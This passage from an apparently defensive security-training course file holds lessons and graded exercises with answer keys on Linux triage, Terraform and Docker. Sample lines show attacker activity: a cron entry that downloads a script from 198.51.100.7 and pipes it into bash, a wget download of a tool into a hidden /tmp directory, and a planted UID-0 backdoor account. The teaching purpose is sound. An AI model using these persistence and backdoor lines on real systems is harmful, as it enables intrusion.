    { ln: 0, cap: 'The brute-force IP got in. Escalate!', add: [B('c', 76, 66, 'verdict', 'compromised', 'r')], e: [['b', 'c']] }
  ] },
  task: { mode: 'sh', prompt: 'Show the **5** most recent logins with **last**.',
    accept: ['last -n 5', 'last -5', 'last -n5', 'last | head -n 5'],
    mistakes: [
      [/^lastlog/, 'lastlog shows each user\'s single most recent login. For a timeline use last.'],
      [/^who\b/, 'who shows who is logged in right now. last shows the history.']
    ],
    hints: ['last with a count option', 'last -n _'],
    sol: 'last -n 5', out: 'gaby     pts/0   10.0.0.9        Tue Dec  8 09:02   still logged in\nroot     pts/1   185.220.101.4   Tue Dec  8 03:20 - 03:41  (00:21)\ngaby     pts/0   10.0.0.9        Mon Dec  7 17:44 - 18:30  (00:46)' },
  check: [
    { q: 'last shows root logged in from the brute-force IP. What does that mean?', o: ['The attack succeeded', 'The attack failed', 'Nothing, root logs in all the time'], a: 0, why: 'A successful session from the attacker\'s IP means they got in. This becomes an incident.' }
  ],
  soc: 'Checking last after every brute-force alert is how you turn "attempted" into "succeeded" or "blocked".', wsl: 'In WSL: run last. You may see only your own sessions, or nothing, which is normal for WSL.' },

{ id: 'lx14', topic: 'lx', week: 7, title: 'cron: scheduled tasks', min: 13,
  analogy: 'cron is an alarm clock for commands. Attackers set their own alarm so their malware wakes up again every few minutes.',
  learn: [
    '[[cron|The Linux scheduler. It runs commands at set times, written as five time fields then the command.]] runs commands on a schedule. Each user has a crontab; `crontab -l` lists yours.',
    'A line like `*/5 * * * * curl http://x/m.sh | bash` runs every 5 minutes. That\'s [[persistence|Any trick an attacker uses to keep access after a reboot or password change.]]: even if you kill the malware, cron brings it back.'
  ],
  steps: ['`crontab`', 'List: `-l`', 'Read each line: time fields, then the command'],
  viz: { file: 'crontab', lang: 'sh', code: ['0 2 * * * /usr/local/bin/backup.sh', '*/5 * * * * curl -s http://198.51.100.7/m.sh | bash'], steps: [
    { ln: 0, cap: '2 a.m. daily backup: normal', add: [B('a', 26, 30, '0 2 * * *', 'backup.sh', 'g')] },
    { ln: 1, cap: 'Every 5 minutes, download and run a script', add: [B('b', 26, 70, '*/5 * * * *', 'curl | bash', 'r')] },
    { ln: 1, cap: 'Kill the malware, and cron brings it back', add: [N('m', 78, 70, 'miner', 'r')], e: [['b', 'm']] }
  ] },
  task: { mode: 'sh', prompt: 'List the current user\'s **crontab**.',
    accept: ['crontab -l', 'sudo crontab -l'],
    mistakes: [
      [/crontab\s+-e/, '-e opens it for editing. To just look, use -l (list).'],
      [/crontab\s+-r/, 'Careful: -r REMOVES the crontab. List with -l.'],
      [/^cron\s/, 'The command is crontab.']
    ],
    hints: ['crontab with the list flag', 'crontab -_'],
    sol: 'crontab -l', out: '0 2 * * * /usr/local/bin/backup.sh\n*/5 * * * * curl -s http://198.51.100.7/m.sh | bash' },
  check: [
    { q: 'What does */5 in the first field mean?', o: ['Every 5 minutes', 'At 5 a.m.', 'On the 5th of the month'], a: 0, why: 'The first field is minutes. */5 means every fifth minute.' }
  ],
  soc: 'Cron jobs, systemd services and SSH keys are the big three places to check for Linux persistence.' },

{ id: 'lx15', topic: 'lx', week: 8, title: 'history: what was typed', min: 11,
  analogy: 'Bash history is the shell\'s diary. A careless intruder leaves their own diary open on the desk.',
  learn: [
    'Bash remembers commands in `~/.bash_history`. `history` prints them numbered. Combined with grep you can search it: `history | grep wget`.',
    'Attackers often download tools with `wget` or `curl`, so searching history for them shows what was pulled onto the box. Careful attackers clear history, so an empty or deleted file is itself a clue.'
  ],
  steps: ['`history`', 'Pipe: `|`', 'Search: `grep wget`'],
  viz: { file: 'shell', lang: 'sh', code: ['history | grep wget'], steps: [
    { ln: 0, cap: 'history: every command, numbered', add: [B('h', 18, 50, 'history', '512 commands', 'm')] },
    { ln: 0, cap: 'grep wget keeps download commands only', add: [B('g', 52, 50, 'grep', 'wget', 'p')], e: [['h', 'g']] },
    { ln: 0, cap: 'The attacker\'s download, with its URL', add: [B('o', 86, 50, '411', 'wget http://198.51.100.7/x', 'r')], e: [['h', 'g'], ['g', 'o']] }
  ] },
  task: { mode: 'sh', prompt: 'Search your shell **history** for lines containing **wget**.',
    accept: ['history | grep wget', 'cat ~/.bash_history | grep wget', 'grep wget ~/.bash_history'],
    mistakes: [
      [/^grep\s+wget\s*$/, 'grep needs something to search: pipe history into it.'],
      [/history\s+grep/, 'Add a pipe between them: history | grep wget']
    ],
    hints: ['history, a pipe, then grep', 'history | grep ____'],
    sol: 'history | grep wget', out: '  411  wget http://198.51.100.7/x -O /tmp/.x/run\n  498  history | grep wget' },
  check: [
    { q: 'A root account\'s .bash_history is suddenly empty. What could that mean?', o: ['Someone cleared their tracks', 'Bash is broken', 'Nothing ever happened'], a: 0, why: 'Clearing history is a common anti-forensics step. The missing history is a clue in itself.' }
  ],
  soc: 'History files are quick wins during Linux triage: they often show exactly what an intruder ran.' },

{ id: 'lx16', topic: 'lx', week: 8, title: 'Your first bash script', min: 13,
  analogy: 'A script is a recipe card for the shell. Making it executable is laminating the card so the kitchen will actually use it.',
  learn: [
    'A [[bash script|A text file of shell commands run top to bottom. It starts with #!/bin/bash so Linux knows which program runs it.]] is just commands in a file. The first line, `#!/bin/bash`, is the [[shebang|The #! line at the top of a script naming the program that should run it.]].',
    'New files aren\'t allowed to run. `chmod +x check.sh` adds the execute permission (the x from week 3), then `./check.sh` runs it.'
  ],
  steps: ['Write the script (done for you)', 'Make it executable: `chmod +x check.sh`', 'Run it: `./check.sh`'],
  viz: { file: 'check.sh', lang: 'sh', code: ['#!/bin/bash', 'echo "Failed logins today:"', 'grep "Failed password" /var/log/auth.log | wc -l'], steps: [
    { ln: 0, cap: 'The shebang names bash as the runner', add: [C('s', 20, 26, '#!/bin/bash', 'p')] },
    { ln: [1, 2], cap: 'Your week 2 pipeline, saved for reuse', add: [B('b', 56, 26, 'body', 'grep | wc -l', 'b')], e: [['s', 'b']] },
    { ln: -1, cap: 'chmod +x adds execute permission', add: [B('p', 30, 72, 'rw-', '-> rwx', 'a')] },
    { ln: -1, cap: './check.sh runs it any time', add: [C('o', 76, 72, '37', 'g')], e: [['p', 'o']] }
  ] },
  task: { mode: 'sh', prompt: 'Make **check.sh** executable.', given: '$ cat check.sh\n#!/bin/bash\necho "Failed logins today:"\ngrep "Failed password" /var/log/auth.log | wc -l',
    accept: ['chmod +x check.sh', 'chmod u+x check.sh', 'chmod 755 check.sh', 'chmod 700 check.sh', 'chmod a+x check.sh'],
    mistakes: [
      [/chmod\s+777/, '777 lets everyone on the system edit your script. Too open. Use +x.'],
      [/^\.\/check\.sh/, 'Not yet: it isn\'t executable. Run chmod first.'],
      [/chmod\s+x\s/, 'Add a plus sign: +x means "add execute".']
    ],
    hints: ['chmod adds permissions. Execute is x.', 'chmod +_ check.sh'],
    sol: 'chmod +x check.sh', out: '$ ./check.sh\nFailed logins today:\n37' },
  check: [
    { q: 'Why is chmod 777 a bad idea for a script?', o: ['Anyone could change what it does', 'It makes it run slower', 'It deletes the file'], a: 0, why: 'Writable by everyone means any user could add malicious commands that run when you execute it.' }
  ],
  soc: 'Saving your go-to triage commands as scripts makes every investigation faster and consistent.', wsl: 'In WSL: nano check.sh, paste the lines, save, then chmod +x check.sh and ./check.sh.' },

/* ============================ TERRAFORM 9-16 ============================ */
{ id: 'tf9', topic: 'tf', week: 5, title: 'Security groups: the firewall', min: 14,
  analogy: 'A security group is the guest list at the door: only addresses on the list get in, and only through the doors you name.',
  learn: [
    'In AWS, a [[security group|A virtual firewall around a cloud server. Its rules say which ports are open and to which IP ranges.]] controls traffic to a server. Each `ingress` rule opens a port range to a set of IPs.',
    'IP ranges are written in [[CIDR|A way to write an IP range: 10.0.0.0/16 means every address starting 10.0. The smaller the number after the slash, the bigger the range.]] notation. `cidr_blocks = ["10.0.0.0/16"]` allows only the internal network.'
  ],
  steps: ['Inside the ingress block', 'Name the allowed range: `cidr_blocks = ["10.0.0.0/16"]`', 'Note the list brackets around the range'],
  viz: { file: 'sg.tf', lang: 'hcl', code: ['ingress {', '  from_port   = 22', '  to_port     = 22', '  protocol    = "tcp"', '  cidr_blocks = ["10.0.0.0/16"]', '}'], steps: [
    { ln: [1, 2, 3], cap: 'Open port 22 (SSH) over TCP', add: [B('p', 50, 30, 'port', '22 / tcp', 'p')] },
    { ln: 4, cap: 'Only from the internal range', add: [N('in', 16, 70, '10.0.x.x', 'g'), N('out', 84, 70, 'internet', 'r')], e: [['in', 'p']] },
    { ln: 4, cap: 'The internet is not on the guest list', add: [T('n', 84, 92, 'blocked')] }
  ] },
  task: { mode: 'hcl', file: 'sg.tf', prompt: 'Write the line that allows only the range **10.0.0.0/16**, using **cidr_blocks** and a list.',
    accept: ['cidr_blocks = ["10.0.0.0/16"]'],
    mistakes: [
      [/0\.0\.0\.0\/0/, 'That\'s the whole internet! Use the internal range 10.0.0.0/16.'],
      [/cidr_blocks\s*=\s*"10/, 'cidr_blocks takes a list: put square brackets around it, ["10.0.0.0/16"]'],
      [/cidr_block\s*=/, 'The setting is plural here: cidr_blocks']
    ],
    hints: ['cidr_blocks = [ ... ]', 'cidr_blocks = ["10.0.0.0/__"]'],
    sol: 'cidr_blocks = ["10.0.0.0/16"]', out: '$ terraform plan\n  + ingress {\n      + cidr_blocks = ["10.0.0.0/16"]\n      + from_port   = 22\n    }' },
  check: [
    { q: 'Which range is bigger: /16 or /24?', o: ['/16', '/24', 'Same size'], a: 0, why: 'Fewer fixed bits means more addresses. /16 is 65,536 addresses; /24 is 256.' }
  ],
  soc: 'Reviewing security group changes is how cloud SOCs catch an accidentally exposed server before attackers do.' },

{ id: 'tf10', topic: 'tf', week: 5, title: 'Spot the open door: 0.0.0.0/0', min: 11,
  analogy: '0.0.0.0/0 is a guest list that just says "everyone". The bouncer stops checking.',
  learn: [
    '`0.0.0.0/0` means every IPv4 address on the internet. On a web port like 443 that might be fine. On admin ports like 22 (SSH) or 3389 (RDP), it\'s an open invitation to brute force.',
    'Reading Terraform is a security skill: in a code review, find each ingress rule, read its port and its CIDR, and flag admin ports open to `0.0.0.0/0`.'
  ],
  steps: ['Find each ingress block', 'Read the port', 'Check the CIDR: is it 0.0.0.0/0?', 'Flag admin ports open to the world'],
  viz: { file: 'sg.tf', lang: 'hcl', code: ['ingress { from_port = 443  cidr_blocks = ["0.0.0.0/0"] }', 'ingress { from_port = 3389 cidr_blocks = ["0.0.0.0/0"] }'], steps: [
    { ln: 0, cap: '443 (HTTPS) open to all: normal for a website', add: [B('a', 30, 34, '443', 'world', 'g')] },
    { ln: 1, cap: '3389 (RDP) open to all: danger', add: [B('b', 30, 70, '3389', 'world', 'r')] },
    { ln: 1, cap: 'Attackers scan the whole internet for open RDP', add: [N('x', 80, 70, 'scanners', 'r')], e: [['x', 'b']] }
  ] },
  task: { mode: 'text', prompt: 'Read this config. Type the **port number** that is dangerously open to the whole internet.', given: 'ingress {\n  from_port   = 443\n  to_port     = 443\n  cidr_blocks = ["0.0.0.0/0"]\n}\ningress {\n  from_port   = 22\n  to_port     = 22\n  cidr_blocks = ["0.0.0.0/0"]\n}\ningress {\n  from_port   = 5432\n  to_port     = 5432\n  cidr_blocks = ["10.0.0.0/16"]\n}',
    accept: ['22', 'port 22'],
    mistakes: [
      [/443/, '443 is HTTPS. A public website is supposed to be reachable. Look for an admin port.'],
      [/5432/, '5432 (the database) is limited to 10.0.0.0/16, the internal network. Good!']
    ],
    hints: ['Which rules use 0.0.0.0/0?', 'Of those, which port is for logging in remotely?'],
    sol: '22', out: 'Flagged: SSH (22) open to 0.0.0.0/0. Fix: restrict to the VPN range.' },
  check: [
    { q: 'Which port is the bigger worry open to 0.0.0.0/0?', o: ['443 HTTPS', '3389 RDP', 'Both are equally fine'], a: 1, why: 'RDP is remote desktop: open to the world, it gets brute-forced constantly. HTTPS is meant to be public.' }
  ],
  soc: 'Exposed SSH and RDP are among the most common root causes of breaches. Spotting them in code stops them before deploy.' },

{ id: 'tf11', topic: 'tf', week: 6, title: 'state list: what Terraform tracks', min: 11,
  analogy: 'The state file is Terraform\'s inventory list. state list reads you the inventory, one item per line.',
  learn: [
    'Terraform remembers every resource it built in the [[state|A file (terraform.tfstate) where Terraform records what it created and how. It can hold secrets, so it must be protected.]]. `terraform state list` prints each one by address, like `aws_s3_bucket.logs`.',
    'It\'s a quick inventory: if something exists in the cloud but not in the list, someone created it outside Terraform, which is worth asking about.'
  ],
  steps: ['`terraform`', '`state`', '`list`'],
  viz: { file: 'shell', lang: 'sh', code: ['terraform state list'], steps: [
    { ln: 0, cap: 'terraform.tfstate holds the inventory', add: [B('s', 18, 50, 'state', 'terraform.tfstate', 'p')] },
    { ln: 0, cap: 'state list prints every tracked resource', add: [C('a', 64, 26, 'aws_s3_bucket.logs', 'b'), C('b', 64, 50, 'aws_security_group.web', 'b'), C('c', 64, 74, 'aws_instance.web', 'b')], e: [['s', 'a'], ['s', 'b'], ['s', 'c']] }
  ] },
  task: { mode: 'sh', prompt: 'List every resource in the Terraform **state**.',
    accept: ['terraform state list'],
    mistakes: [
      [/terraform\s+list/, 'list is a subcommand of state: terraform state list'],
      [/terraform\s+show/, 'show prints full details. For a short inventory, use terraform state list.'],
      [/cat\s+terraform\.tfstate/, 'That dumps raw JSON, possibly with secrets on screen. Use terraform state list.']
    ],
    hints: ['Three words.', 'terraform state ____'],
    sol: 'terraform state list', out: 'aws_instance.web\naws_s3_bucket.logs\naws_security_group.web' },
  check: [
    { q: 'Why must the state file be protected?', o: ['It can contain secrets like passwords in plain text', 'It is very large', 'It is needed for printing'], a: 0, why: 'State records resource attributes, which can include database passwords and keys.' }
  ],
  soc: 'A leaked tfstate file in a public repo or bucket is a real-world way attackers find cloud credentials.' },

{ id: 'tf12', topic: 'tf', week: 6, title: 'Sensitive variables', min: 12,
  analogy: 'sensitive = true is an envelope marked confidential: it still gets delivered, but nobody reads it out loud in the lobby.',
  learn: [
    'Passwords and API keys often pass through variables. By default Terraform prints values in `plan` output and logs, where colleagues and CI systems can see them.',
    'Add `sensitive = true` inside the variable block and Terraform shows `(sensitive value)` instead. It\'s still stored in state, so protect that too.'
  ],
  steps: ['`variable "db_password" {`', 'Inside: `sensitive = true`', 'Close with `}`'],
  viz: { file: 'vars.tf', lang: 'hcl', code: ['variable "db_password" {', '  sensitive = true', '}'], steps: [
    { ln: 0, cap: 'A variable carrying a secret', add: [B('v', 18, 50, 'variable', 'db_password', 'a')] },
    { ln: 1, cap: 'sensitive = true hides it in output', add: [B('p', 56, 50, 'plan output', '(sensitive value)', 'g')], e: [['v', 'p']] },
    { ln: -1, cap: 'Without it: the password in plain text in CI logs', add: [T('n', 56, 84, 'password = "Winter2026!"  <- leaked')] }
  ] },
  task: { mode: 'hcl', file: 'vars.tf', rows: 3, prompt: 'Declare a variable **"db_password"** marked **sensitive = true**. (3 lines)',
    accept: ['variable "db_password" {\n  sensitive = true\n}', 'variable "db_password" {\n  type = string\n  sensitive = true\n}'],
    mistakes: [
      [/sensitive\s*=\s*"true"/, 'true is a boolean, not text: no quotes.'],
      [/sensitive\s*:\s*true/, 'HCL uses = not a colon.'],
      [/secret\s*=/, 'The setting is called sensitive.']
    ],
    hints: ['variable "db_password" { ... }', 'Inside: sensitive = true'],
    sol: 'variable "db_password" {\n  sensitive = true\n}', out: '$ terraform plan\n  + password = (sensitive value)' },
  check: [
    { q: 'Does sensitive = true remove the secret from the state file?', o: ['Yes', 'No, it only hides it from output', 'Only on AWS'], a: 1, why: 'It masks plan and log output. The value is still in state, so state must be encrypted and access-controlled.' }
  ],
  soc: 'Secrets leaking into CI logs is a common finding; sensitive = true is the cheap first fix.' },

{ id: 'tf13', topic: 'tf', week: 7, title: 'Modules: reusable blueprints', min: 13,
  analogy: 'A module is a flat-pack furniture kit: the security team designs it once, and everyone builds the same safe shelf.',
  learn: [
    'A [[module|A folder of Terraform files you can reuse. You call it with a module block and a source path.]] packages resources into a reusable kit. `source` says where the kit lives.',
    'Security teams publish hardened modules (private buckets, locked-down networks) so every project gets safe defaults without copy-pasting.'
  ],
  steps: ['`module "network" {`', 'Inside: `source = "./modules/network"`', 'Close with `}`'],
  viz: { file: 'main.tf', lang: 'hcl', code: ['module "network" {', '  source = "./modules/network"', '}'], steps: [
    { ln: 0, cap: 'Call a module and name it network', add: [B('m', 20, 50, 'module', 'network', 'p')] },
    { ln: 1, cap: 'source points to the kit\'s folder', add: [B('k', 56, 50, 'folder', './modules/network', 'b')], e: [['m', 'k']] },
    { ln: -1, cap: 'The kit builds vpc, subnets and firewall rules', add: [C('a', 86, 26, 'vpc', 'g'), C('b', 86, 50, 'subnets', 'g'), C('c', 86, 74, 'sg', 'g')], e: [['m', 'k'], ['k', 'a'], ['k', 'b'], ['k', 'c']] }
  ] },
  task: { mode: 'hcl', file: 'main.tf', rows: 3, prompt: 'Call a module named **"network"** with **source = "./modules/network"**. (3 lines)',
    accept: ['module "network" {\n  source = "./modules/network"\n}'],
    mistakes: [
      [/resource\s+"network"/, 'Calling a kit uses a module block, not resource.'],
      [/path\s*=/, 'The setting is source.'],
      [/source\s*=\s*\.\//, 'The path is text: put it in quotes.']
    ],
    hints: ['module "network" { ... }', 'Inside: source = "./modules/network"'],
    sol: 'module "network" {\n  source = "./modules/network"\n}', out: '$ terraform init\nInitializing modules...\n- network in modules/network' },
  check: [
    { q: 'Why do security teams like shared modules?', o: ['Safe defaults are reused everywhere', 'They make plans shorter', 'They skip terraform init'], a: 0, why: 'Fix a setting once in the module and every project using it inherits the safe version.' }
  ],
  soc: 'Knowing modules helps you trace where a misconfiguration came from: one bad module can affect dozens of systems.' },

{ id: 'tf14', topic: 'tf', week: 7, title: 'Remote state, safely', min: 12,
  analogy: 'Keeping state on your laptop is like keeping the only house key in your pocket. Remote state is a shared safe with a lock.',
  learn: [
    'Teams store state remotely, often in an S3 bucket, using a `backend` block. That way everyone shares one copy and nobody overwrites each other.',
    'Because state can hold secrets, turn on encryption: `encrypt = true` in the S3 backend. Also lock down who can read the bucket.'
  ],
  steps: ['Inside `backend "s3" { ... }`', 'Add: `encrypt = true`'],
  viz: { file: 'backend.tf', lang: 'hcl', code: ['terraform {', '  backend "s3" {', '    bucket  = "corp-tf-state"', '    key     = "prod/terraform.tfstate"', '    encrypt = true', '  }', '}'], steps: [
    { ln: [1, 2, 3], cap: 'State lives in a shared S3 bucket', add: [B('b', 50, 30, 'S3', 'corp-tf-state', 'b')] },
    { ln: 4, cap: 'encrypt = true: stored encrypted at rest', add: [C('l', 50, 62, 'encrypted', 'g')], e: [['b', 'l']] },
    { ln: -1, cap: 'The team shares one locked copy', add: [N('a', 14, 30, 'dev1', 'm'), N('c', 86, 30, 'CI', 'm')], e: [['b', 'l'], ['a', 'b'], ['c', 'b']] }
  ] },
  task: { mode: 'hcl', file: 'backend.tf', prompt: 'Inside the S3 backend block, write the line that turns on **encryption**.',
    accept: ['encrypt = true'],
    mistakes: [
      [/encrypted\s*=|encryption\s*=/, 'The S3 backend setting is encrypt.'],
      [/encrypt\s*=\s*"true"/, 'Booleans have no quotes: encrypt = true']
    ],
    hints: ['One setting, one boolean.', 'encrypt = ____'],
    sol: 'encrypt = true', out: '$ terraform init\nSuccessfully configured the backend "s3"!' },
  check: [
    { q: 'Why store state remotely instead of on a laptop?', o: ['One shared, protected copy for the team', 'It makes Terraform faster', 'Laptops can\'t run Terraform'], a: 0, why: 'A shared remote copy avoids conflicts and can be encrypted and access-controlled.' }
  ],
  soc: 'Public or unencrypted state buckets show up in cloud security findings, and you\'ll know why they matter.' },

{ id: 'tf15', topic: 'tf', week: 8, title: 'Scanning with Checkov', min: 12,
  analogy: 'Checkov is a building inspector who reads the blueprint before construction starts and flags every missing fire exit.',
  learn: [
    '[[Checkov|A free tool that scans infrastructure code, like Terraform, for security misconfigurations before it is deployed.]] reads your `.tf` files and checks them against hundreds of rules: public buckets, open ports, missing encryption.',
    '`checkov -d .` scans the current directory. Each failed check names the resource, the file and line, and the rule ID, so you can fix it before `apply`.'
  ],
  steps: ['`checkov`', 'Directory flag: `-d`', 'Current folder: `.`'],
  viz: { file: 'shell', lang: 'sh', code: ['checkov -d .'], steps: [
    { ln: 0, cap: 'Checkov reads every .tf file in the folder', add: [B('d', 18, 50, 'folder', 'main.tf sg.tf', 'm')] },
    { ln: 0, cap: 'Hundreds of rules checked', add: [B('c', 52, 50, 'checkov', '400+ rules', 'p')], e: [['d', 'c']] },
    { ln: 0, cap: 'Failures point at the exact resource', add: [C('f1', 86, 30, 'FAILED: port 22 open', 'r'), C('f2', 86, 70, 'PASSED: 41', 'g')], e: [['d', 'c'], ['c', 'f1'], ['c', 'f2']] }
  ] },
  task: { mode: 'sh', prompt: 'Scan the **current directory** with **checkov**.',
    accept: ['checkov -d .', 'checkov --directory .', 'checkov -d ./'],
    mistakes: [
      [/checkov\s+-f\s+\./, '-f scans one file. For a whole folder use -d.'],
      [/checkov\s*$/, 'Tell it what to scan: -d .'],
      [/terraform\s+validate/, 'validate checks syntax, not security. Use checkov.']
    ],
    hints: ['checkov -_ .', 'd for directory, dot for here.'],
    sol: 'checkov -d .', out: 'Passed checks: 41, Failed checks: 2\n\nCheck: CKV_AWS_24: "Ensure no security groups allow ingress from 0.0.0.0/0 to port 22"\n\tFAILED for resource: aws_security_group.web\n\tFile: /sg.tf:8-13' },
  check: [
    { q: 'When is the best time to run Checkov?', o: ['Before apply, so problems never reach the cloud', 'After a breach', 'Only once a year'], a: 0, why: 'Catching misconfigurations in code is cheaper and safer than cleaning them up after deployment.' }
  ],
  soc: 'Many teams run Checkov in CI so risky changes are blocked automatically. Reading its findings is a cloud security analyst skill.' },

{ id: 'tf16', topic: 'tf', week: 8, title: 'destroy: tear down a lab', min: 11,
  analogy: 'destroy is checking out of the hotel: Terraform returns every key it was given, so you stop paying for the room.',
  learn: [
    '`terraform destroy` deletes every resource in the state. Like apply, it shows a plan first and asks you to type yes.',
    'It\'s perfect for practice labs and test environments: build, learn, destroy, so nothing is left running, costing money or exposed. Never run it in production without a very good reason.'
  ],
  steps: ['`terraform`', '`destroy`', 'Read the plan, then type yes'],
  viz: { file: 'shell', lang: 'sh', code: ['terraform destroy'], steps: [
    { ln: 0, cap: 'Terraform reads the state inventory', add: [B('s', 18, 50, 'state', '3 resources', 'p')] },
    { ln: 0, cap: 'Plan: 3 to destroy. Type yes to confirm', add: [B('p', 52, 50, 'plan', '- 3 to destroy', 'r')], e: [['s', 'p']] },
    { ln: 0, cap: 'Everything removed. Nothing left exposed', add: [C('o', 86, 50, 'clean', 'g')], e: [['s', 'p'], ['p', 'o']] }
  ] },
  task: { mode: 'sh', prompt: 'Tear down everything this Terraform lab created.',
    accept: ['terraform destroy'],
    mistakes: [
      [/-auto-approve/, 'That skips the safety question. For deletes, read the plan and confirm yourself.'],
      [/terraform\s+delete|terraform\s+remove/, 'The command is terraform destroy.'],
      [/rm\s+-rf/, 'Deleting files doesn\'t delete cloud resources. Terraform must destroy them.']
    ],
    hints: ['One word after terraform.', 'terraform d______'],
    sol: 'terraform destroy', out: 'Plan: 0 to add, 0 to change, 3 to destroy.\n\nDo you really want to destroy all resources?\n  Enter a value: yes\n\nDestroy complete! Resources: 3 destroyed.' },
  check: [
    { q: 'Why destroy practice labs when you\'re done?', o: ['Forgotten resources cost money and can be exposed', 'Terraform requires it', 'To free up laptop space'], a: 0, why: 'Old test servers are often unpatched and forgotten, a favorite way in for attackers.' }
  ],
  soc: 'Forgotten test resources ("shadow IT") are a common source of incidents. Clean teardown is part of security hygiene.' },

/* ============================ DOCKER 9-16 ============================ */
{ id: 'dk9', topic: 'dk', week: 5, title: 'Volumes: a drawer that stays', min: 12,
  analogy: 'A container is a hotel room that\'s wiped after you leave. A volume is a locker in the lobby that keeps your stuff.',
  learn: [
    'Files written inside a container disappear when it\'s removed. A [[volume|Storage managed by Docker that lives outside any one container, so data survives restarts and removals.]] keeps data outside the container.',
    '`docker volume create evidence` makes a named volume. Later you attach it with `-v evidence:/data`. Handy for keeping tool output, like scan results, between runs.'
  ],
  steps: ['`docker volume`', 'Action: `create`', 'Name: `evidence`'],
  viz: { file: 'shell', lang: 'sh', code: ['docker volume create evidence', 'docker run -v evidence:/data alpine'], steps: [
    { ln: 0, cap: 'Create a named volume', add: [B('v', 50, 74, 'volume', 'evidence', 'a')] },
    { ln: 1, cap: 'Attach it to a container at /data', add: [B('c', 50, 26, 'container', '/data', 'b')], e: [['c', 'v']] },
    { ln: 1, cap: 'Container removed. The volume stays', set: { c: { l: 'removed', c: 'm' } }, add: [T('n', 84, 74, 'data kept')] }
  ] },
  task: { mode: 'sh', prompt: 'Create a Docker volume named **evidence**.',
    accept: ['docker volume create evidence'],
    mistakes: [
      [/docker\s+create\s+volume/, 'Object first, then the action: docker volume create'],
      [/mkdir/, 'mkdir makes a folder on your machine. A Docker volume is made with docker volume create.']
    ],
    hints: ['docker volume ______ evidence', 'The action is create.'],
    sol: 'docker volume create evidence', out: 'evidence' },
  check: [
    { q: 'What happens to files inside a container without a volume when the container is removed?', o: ['They are lost', 'They move to a volume automatically', 'They go to the image'], a: 0, why: 'A container\'s writable layer is deleted with it. Volumes keep data around.' }
  ],
  soc: 'When you analyze malware in a container sandbox, a volume is how you keep the evidence after throwing the sandbox away.' },

{ id: 'dk10', topic: 'dk', week: 5, title: 'exec: run a command inside', min: 12,
  analogy: 'exec is knocking on a running container\'s door and asking it to do one thing for you, without restarting it.',
  learn: [
    '`docker exec` runs a command inside a container that is already running. `docker exec web cat /etc/passwd` reads that file from inside the `web` container.',
    'Analysts use it to look around a suspicious container: which users exist, which processes run, what\'s in /tmp. Add `-it` and a shell (`docker exec -it web sh`) for an interactive look.'
  ],
  steps: ['`docker exec`', 'Container: `web`', 'Command: `cat /etc/passwd`'],
  viz: { file: 'shell', lang: 'sh', code: ['docker exec web cat /etc/passwd'], steps: [
    { ln: 0, cap: 'web is already running', add: [B('c', 50, 40, 'web', 'running', 'g')] },
    { ln: 0, cap: 'exec sends one command inside', add: [C('cmd', 14, 40, 'cat /etc/passwd', 'p')], e: [['cmd', 'c']] },
    { ln: 0, cap: 'Its output comes back to you', add: [B('o', 86, 40, 'output', 'root, www-data, backdoor', 'r')], e: [['cmd', 'c'], ['c', 'o']] }
  ] },
  task: { mode: 'sh', prompt: 'Run **cat /etc/passwd** inside the running container **web**.',
    accept: ['docker exec web cat /etc/passwd', 'docker exec -it web cat /etc/passwd'],
    mistakes: [
      [/docker\s+run/, 'run starts a NEW container. To use the running one, use exec.'],
      [/docker\s+exec\s+cat/, 'Name the container first: docker exec web cat /etc/passwd'],
      [/docker\s+attach/, 'attach connects to the main process. exec runs a new command.']
    ],
    hints: ['docker exec CONTAINER COMMAND', 'docker exec web ___ /etc/passwd'],
    sol: 'docker exec web cat /etc/passwd', out: 'root:x:0:0:root:/root:/bin/sh\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\nbackdoor:x:0:0::/tmp:/bin/sh' },
  check: [
    { q: 'In the output, a user "backdoor" has UID 0. Why is that alarming?', o: ['UID 0 means root powers', 'UID 0 means no password', 'It is a normal web user'], a: 0, why: 'Any account with UID 0 is effectively root. An unknown one is a planted backdoor.' }
  ],
  soc: 'exec lets you inspect a live container during an incident without restarting it and losing evidence.' },

{ id: 'dk11', topic: 'dk', week: 6, title: 'Networks: who can talk', min: 11,
  analogy: 'Docker networks are rooms in an office. Containers in the same room can chat; different rooms need a door.',
  learn: [
    'Docker connects containers through [[networks|Virtual networks that decide which containers can reach each other. bridge is the default.]]. `docker network ls` lists them: `bridge` (default), `host` (shares the machine\'s network) and any you create.',
    'Putting a database on its own network that only the app can reach limits what an attacker can touch if one container is compromised.'
  ],
  steps: ['`docker network`', 'Action: `ls`'],
  viz: { file: 'shell', lang: 'sh', code: ['docker network ls'], steps: [
    { ln: 0, cap: 'frontend: web talks to the internet', add: [N('w', 30, 30, 'web', 'b'), C('f', 30, 60, 'frontend', 'm')] },
    { ln: 0, cap: 'backend: only api and db', add: [N('a', 64, 30, 'api', 'b'), N('d', 86, 60, 'db', 'g'), C('b', 64, 76, 'backend', 'm')], e: [['w', 'a'], ['a', 'd']] },
    { ln: 0, cap: 'web can\'t reach db directly', add: [T('n', 40, 90, 'web -/-> db')] }
  ] },
  task: { mode: 'sh', prompt: 'List Docker **networks**.',
    accept: ['docker network ls', 'docker network list'],
    mistakes: [
      [/docker\s+networks/, 'The object is singular: docker network ls'],
      [/docker\s+ls\s+network/, 'Object first, then action: docker network ls']
    ],
    hints: ['docker network __', 'ls means list.'],
    sol: 'docker network ls', out: 'NETWORK ID     NAME       DRIVER\n8c1d3f2a9b10   bridge     bridge\n2e4f6a8c0d12   host       host\n5a7b9c1d3e5f   backend    bridge' },
  check: [
    { q: 'Why put the database on a separate network?', o: ['To limit what a hacked web container can reach', 'Databases need more speed', 'Docker requires it'], a: 0, why: 'Network segmentation keeps one compromised container from reaching everything.' }
  ],
  soc: 'Segmentation, in containers or offices, limits how far an attacker can move. That idea shows up all over SAL1.' },

{ id: 'dk12', topic: 'dk', week: 6, title: 'inspect: the full file', min: 12,
  analogy: 'inspect is pulling a container\'s full personnel file: where it came from, what it mounts, what it can touch.',
  learn: [
    '`docker inspect web` prints a container\'s full configuration as JSON: image, environment variables, mounts, network, and whether it\'s [[privileged|A container with almost all the host\'s powers. If it\'s compromised, the host likely is too.]].',
    'Security checks to read: `"Privileged": true`, mounts of `/` or `/var/run/docker.sock`, and secrets sitting in `Env`.'
  ],
  steps: ['`docker inspect`', 'Container: `web`', 'Scan for Privileged, Mounts and Env'],
  viz: { file: 'shell', lang: 'sh', code: ['docker inspect web'], steps: [
    { ln: 0, cap: 'Full JSON file for the container', add: [B('i', 18, 50, 'inspect', 'web', 'p')] },
